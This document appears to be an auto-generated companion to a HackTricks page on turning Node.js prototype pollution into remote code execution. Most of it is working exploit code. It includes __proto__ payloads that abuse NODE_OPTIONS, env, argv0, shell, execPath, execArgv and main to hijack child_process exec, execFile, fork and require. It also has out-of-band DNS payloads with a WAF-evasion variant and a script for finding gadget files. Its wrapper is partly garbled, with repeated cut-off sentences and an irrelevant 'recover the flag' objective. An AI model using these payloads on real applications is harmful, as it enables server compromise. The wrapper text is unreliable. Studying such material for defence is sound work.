# Prototype Pollution to RCE

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7D7A00E93A5A378B`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Imagine a real JS using some code like the following one:

## Concept

Imagine a real JS using some code like the following one:

## Objective

Reproduce the documented solution for Prototype Pollution to RCE and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerable Code
- PP2RCE via env vars
- Poisoning `__proto__
- PP2RCE via env vars + cmdline

## Tools

wget, file, git

## Phases

### analysis: Vulnerable Code

Imagine a real JS using some code like the following one:

```javascript
const { execSync, fork } = require('child_process');

function isObject(obj) {
    console.log(typeof obj);
    return typeof obj === 'function' || typeof obj === 'object';
}

// Function vulnerable to prototype pollution
function merge(target, source) {
    for (let key in source) {
        if (isObject(target[key]) && isObject(source[key])) {
            merge(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
    return target;
}

function clone(target) {
    return merge({}, target);
}

// Run prototype pollution with user input
// Check in the next sections what payload put here to execute arbitrary code
clone(USERINPUT);

// Spawn process, this will call the gadget that poputales env variables
// Create an a_file.js file in the current dir: `echo a=2 > a_file.js`
var proc = fork('a_file.js');
```

### exploitation: PP2RCE via env vars

PP2RCE means Prototype Pollution to RCE (Remote Code Execution). According to this writeup when a process is spawned with some method from child_process (like fork or spawn or others) it calls the method normalizeSpawnArguments which a prototype pollution gadget to create new env vars: Check that code you can see it's possible en poison envPairs just by polluting the attribute .env.

```javascript
//See code in https://github.com/nodejs/node/blob/02aa8c22c26220e16616a88370d111c0229efe5e/lib/child_process.js#L638-L686

var env = options.env || process.env;
var envPairs = [];
[...]
let envKeys = [];
// Prototype values are intentionally included.
for (const key in env) {
  ArrayPrototypePush(envKeys, key);
}
[...]
for (const key of envKeys) {
  const value = env[key];
  if (value !== undefined) {
    ArrayPrototypePush(envPairs, `${key}=${value}`); // <-- Pollution
  }
}
```

### analysis: **Poisoning `__proto__`**

{% hint style="warning" %} Note that due to how the normalizeSpawnArguments function from the child_process library of node works, when something is called in order to set a new env variable for the process you just need to pollute anything.\ For example, if you do proto.avar="valuevar" the process will be spawned with a var called avar with value valuevar. However, in order for the env variable to be the first one you need to pollute the .env attribute and (only in some methods) that var will b

```javascript
const { execSync, fork } = require('child_process');

// Manual Pollution
b = {}
b.__proto__.env = { "EVIL":"console.log(require('child_process').execSync('touch /tmp/pp2rce').toString())//"}
b.__proto__.NODE_OPTIONS = "--require /proc/self/environ"

// Trigger gadget
var proc = fork('./a_file.js');
// This should create the file /tmp/pp2rec

// Abusing the vulnerable code
USERINPUT = JSON.parse('{"__proto__": {"NODE_OPTIONS": "--require /proc/self/environ", "env": { "EVIL":"console.log(require(\\\"child_process\\\").execSync(\\\"touch /tmp/pp2rce\\\").toString())//"}}}')

clone(USERINPUT);

var proc = fork('a_file.js');
// This should create the file /tmp/pp2rec
```

### exploitation: PP2RCE via env vars + cmdline

A similar payload to the previous one with some changes was proposed in this writeup. The main differences are: Instead of storing the nodejs payload inside the file /proc/self/environ, it stores it inside argv0 of /proc/self/cmdline. Then, instead of requiring via NODE_OPTIONS the file /proc/self/environ, it requires /proc/self/cmdline. {% code overflow="wrap" %}

```javascript
const { execSync, fork } = require('child_process');

// Manual Pollution
b = {}
b.__proto__.argv0 = "console.log(require('child_process').execSync('touch /tmp/pp2rce2').toString())//"
b.__proto__.NODE_OPTIONS = "--require /proc/self/cmdline"

// Trigger gadget
var proc = fork('./a_file.js');
// This should create the file /tmp/pp2rec2

// Abusing the vulnerable code
USERINPUT = JSON.parse('{"__proto__": {"NODE_OPTIONS": "--require /proc/self/cmdline", "argv0": "console.log(require(\\\"child_process\\\").execSync(\\\"touch /tmp/pp2rce2\\\").toString())//"}}')

clone(USERINPUT);

var proc = fork('a_file.js');
// This should create the file /tmp/pp2rec
```

### analysis: DNS Interaction

Using the following payloads it's possible to abuse the NODE\_OPTIONS env var we have discussed previously and detect if it worked with a DNS interaction: Or, to avoid WAFs asking for the domain:

Documented artifact:
{
  "__proto__": {
    "argv0":"node",
    "shell":"node",
    "NODE_OPTIONS":"--inspect=id.oastify.com"
  }
}

### analysis: DNS Interaction (command 2)

Using the following payloads it's possible to abuse the NODE\_OPTIONS env var we have discussed previously and detect if it worked with a DNS interaction: Or, to avoid WAFs asking for the domain:

Documented artifact:
{
  "__proto__": {
    "argv0":"node",
    "shell":"node",
    "NODE_OPTIONS":"--inspect=id\"\".oastify\"\".com"
  }
}

### exploitation: PP2RCE vuln child\_process functions

In this section where are going to analyse each function from child_process to execute code and see if we can use any technique to force that function to execute code: exec exploitation {% code overflow="wrap" %} execFile exploitation For execFile to work it MUST execute node for the NODE\_OPTIONS to work.\ If it's not executing node, you need to find how you could alter the execution of whatever it's executing with environment variables and set them. The other techniques work without this requi

```javascript
// environ trick - not working
// It's not possible to pollute the .env attr to create a first env var
// because options.env is null (not undefined)

// cmdline trick - working with small variation
// Working after kEmptyObject (fix)
const { exec } = require('child_process');
p = {}
p.__proto__.shell = "/proc/self/exe" //You need to make sure the node executable is executed
p.__proto__.argv0 = "console.log(require('child_process').execSync('touch /tmp/exec-cmdline').toString())//"
p.__proto__.NODE_OPTIONS = "--require /proc/self/cmdline"
var proc = exec('something');

// stdin trick - not working
// Not using stdin

// Windows
// Working after kEmptyObject (fix)
const { exec } = require('child_process');
p = {}
p.__proto__.shell = "\\\\127.0.0.1\\C$\\Windows\\System32\\calc.exe"
var proc = exec('something');
```

### exploitation: PP2RCE vuln child\_process functions (command 2)

In this section where are going to analyse each function from child_process to execute code and see if we can use any technique to force that function to execute code: exec exploitation {% code overflow="wrap" %} execFile exploitation For execFile to work it MUST execute node for the NODE\_OPTIONS to work.\ If it's not executing node, you need to find how you could alter the execution of whatever it's executing with environment variables and set them. The other techniques work without this requi

```javascript
// environ trick - not working
// It's not possible to pollute the .en attr to create a first env var

// cmdline trick - working with a big requirement
// Working after kEmptyObject (fix)
const { execFile } = require('child_process');
p = {}
p.__proto__.shell = "/proc/self/exe" //You need to make sure the node executable is executed
p.__proto__.argv0 = "console.log(require('child_process').execSync('touch /tmp/execFile-cmdline').toString())//"
p.__proto__.NODE_OPTIONS = "--require /proc/self/cmdline"
var proc = execFile('/usr/bin/node');

// stdin trick - not working
// Not using stdin

// Windows - not working
```

### exploitation: PP2RCE vuln child\_process functions (command 3)

In this section where are going to analyse each function from child_process to execute code and see if we can use any technique to force that function to execute code: exec exploitation {% code overflow="wrap" %} execFile exploitation For execFile to work it MUST execute node for the NODE\_OPTIONS to work.\ If it's not executing node, you need to find how you could alter the execution of whatever it's executing with environment variables and set them. The other techniques work without this requi

```javascript
// environ trick - working
// Working after kEmptyObject (fix)
const { fork } = require('child_process');
b = {}
b.__proto__.env = { "EVIL":"console.log(require('child_process').execSync('touch /tmp/fork-environ').toString())//"}
b.__proto__.NODE_OPTIONS = "--require /proc/self/environ"
var proc = fork('something');

// cmdline trick - working
// Working after kEmptyObject (fix)
const { fork } = require('child_process');
p = {}
p.__proto__.argv0 = "console.log(require('child_process').execSync('touch /tmp/fork-cmdline').toString())//"
p.__proto__.NODE_OPTIONS = "--require /proc/self/cmdline"
var proc = fork('something');

// stdin trick - not working
// Not using stdin

// execArgv trick - working
// Only the fork method has this attribute
// Working after kEmptyObject (fix)
const { fork } = require('child_process');
b = {}
b.__proto__.execPath = "/bin/sh"
b.__proto__.argv0 = "/bin/sh"
b.__proto__.execArgv = ["-c", "touch /tmp/fork-execArgv"]
var proc = fork('./a_file.js');

// Windows
// Working after kEmptyObject (fix)
const { fork } = require('child_process');
b = {}
b.__proto__.execPath = "\\\\127.0.0.1\\C$\\Windows\\System32\\calc.exe"
var proc = fork('./a_file.js');
```

### analysis: Controlling a require file path

In this other writeup the user can control the file path were a require will be executed. In that scenario the attacker just needs to find a .js file inside the system that will execute a spawn method when imported.\ Some examples of common files calling a spawn function when imported are: /path/to/npm/scripts/changelog.js /opt/yarn-v1.22.19/preinstall.js Find more files below The following simple script will search for calls from child\_process without any padding (to avoid showing calls inside

```bash
find / -name "*.js" -type f -exec grep -l "child_process" {} \; 2>/dev/null | while read file_path; do
    grep --with-filename -nE "^[a-zA-Z].*(exec\(|execFile\(|fork\(|spawn\(|execFileSync\(|execSync\(|spawnSync\()" "$file_path" | grep -v "require(" | grep -v "function " | grep -v "util.deprecate" | sed -E 's/.{255,}.*//'
done
# Note that this way of finding child_process executions just importing might not find valid scripts as functions called in the root containing child_process calls won't be found.
```

**Expected:** showing calls inside functions): {% code overflow="wrap" %} Interesting files found by previous script node\_modules/buffer/bin/download-node-tests.

### analysis: Absolute require

If the performed require is absolute (require("bytes")) and the package doesn't contain main in the package.json file, you can pollute the main attribute and make the require execute a different file. {% tabs %} {% tab title="exploit" %} {% code overflow="wrap" %} {% endtab %} {% tab title="malicious.js" %} {% endtabs %}

```javascript
// Create a file called malicious.js in /tmp
// Contents of malicious.js in the other tab

// Install package bytes (it doesn't have a main in package.json)
// npm install bytes

// Manual Pollution
b = {}
b.__proto__.main = "/tmp/malicious.js"

// Trigger gadget
var proc = require('bytes');
// This should execute the file /tmp/malicious.js
// The relative path doesn't even need to exist

// Abusing the vulnerable code
USERINPUT = JSON.parse('{"__proto__": {"main": "/tmp/malicious.js", "NODE_OPTIONS": "--require /proc/self/cmdline", "argv0": "console.log(require(\\\"child_process\\\").execSync(\\\"touch /tmp/pp2rce_absolute\\\").toString())//"}}')

clone(USERINPUT);

var proc = require('bytes');
// This should execute the file /tmp/malicious.js wich create the file /tmp/pp2rec
```

### analysis: Absolute require (command 2)

If the performed require is absolute (require("bytes")) and the package doesn't contain main in the package.json file, you can pollute the main attribute and make the require execute a different file. {% tabs %} {% tab title="exploit" %} {% code overflow="wrap" %} {% endtab %} {% tab title="malicious.js" %} {% endtabs %}

```javascript
const { fork } = require('child_process');
console.log("Hellooo from malicious");
fork("anything");
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
